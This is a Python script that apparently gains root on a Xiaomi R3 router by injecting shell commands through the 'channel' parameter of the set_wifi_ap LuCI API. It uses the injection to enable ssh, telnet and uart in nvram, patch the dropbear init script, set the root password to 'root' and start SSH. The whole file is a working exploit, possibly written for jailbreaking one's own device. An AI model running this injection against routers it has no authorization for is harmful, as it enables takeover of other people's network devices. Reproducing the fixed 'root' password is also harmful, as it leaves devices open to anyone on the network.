#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Try to enable ssh/telnet on Xiaomi R3 via xqnetwork/set_wifi_ap channel injection."""
import json
import os
import socket
import sys
import time
import urllib.parse
import getpass
import invade

R = "192.168.31.1"
STOK = os.path.join(os.path.dirname(os.path.abspath(__file__)), ".stok")


def get_stok():
    if os.path.exists(STOK):
        s = open(STOK).read().strip()
        if invade.stok_alive(R, s):
            print("[*] reuse stok %s..." % s[:10])
            return s
        print("[!] saved stok expired")
    print("[*] login:")
    s = invade.login(R)
    if s:
        open(STOK, "w").write(s)
    return s


def inject(stok, cmd):
    """cmd runs as root; channel param is appended after '1;'"""
    val = "1;" + cmd
    q = urllib.parse.urlencode({
        "ssid": "Xiaomi", "encryption": "NONE", "enctype": "NONE",
        "channel": val}, quote_via=urllib.parse.quote, safe="")
    url = "http://%s/cgi-bin/luci/;stok=%s/api/xqnetwork/set_wifi_ap?%s" % (R, stok, q)
    try:
        r = invade.http_get(url, timeout=20)
    except Exception as e:
        r = "ERR %r" % (e,)
    try:
        j = json.loads(r)
        desc = "code=%s msg=%s" % (j.get("code"), j.get("msg"))
    except Exception:
        desc = r[:150]
    print("      -> %s" % desc)
    return r


def fac():
    try:
        return json.loads(invade.http_get("http://%s/cgi-bin/luci/api/xqsystem/fac_info" % R, timeout=8))
    except Exception as e:
        return {"err": repr(e)}


def port_open(p):
    try:
        s = socket.create_connection((R, p), timeout=2)
        s.close()
        return True
    except OSError:
        return False


def main():
    print("=== before ===")
    print("   ", fac())

    stok = get_stok()
    if not stok:
        sys.exit("no stok")

    print("\n[1] probe: set ssh_en=1")
    inject(stok, "nvram set ssh_en=1;nvram set telnet_en=1;nvram set uart_en=1;nvram commit")
    time.sleep(2)
    f = fac()
    print("   ", f)
    ssh_flag = f.get("ssh")
    if ssh_flag is not True:
        print("\n[!] ssh flag did NOT change -> injection blocked on this firmware")
        return
    print("\n[+] injection works! ssh_en is now true")

    print("\n[2] patch dropbear init script + start it")
    inject(stok,
           "sed -i ':x;N;s/if \\[.*\\; then\\n.*return 0\\n.*fi/#tb/;b x' /etc/init.d/dropbear")
    inject(stok, "printf 'root\\nroot\\n' | passwd root")
    inject(stok, "/etc/init.d/dropbear enable")
    inject(stok, "/etc/init.d/dropbear start")

    print("\n[3] waiting for port 22 ...")
    for _ in range(15):
        time.sleep(2)
        if port_open(22):
            print("\nRESULT: ssh port 22 OPEN  ->  ssh root@%s  (password: root)" % R)
            return
        sys.stdout.write(".")
        sys.stdout.flush()
    print("\nRESULT: port 22 still closed; telnet=%s ssh_flag=%s" % (port_open(23), fac().get("ssh")))


if __name__ == "__main__":
    main()
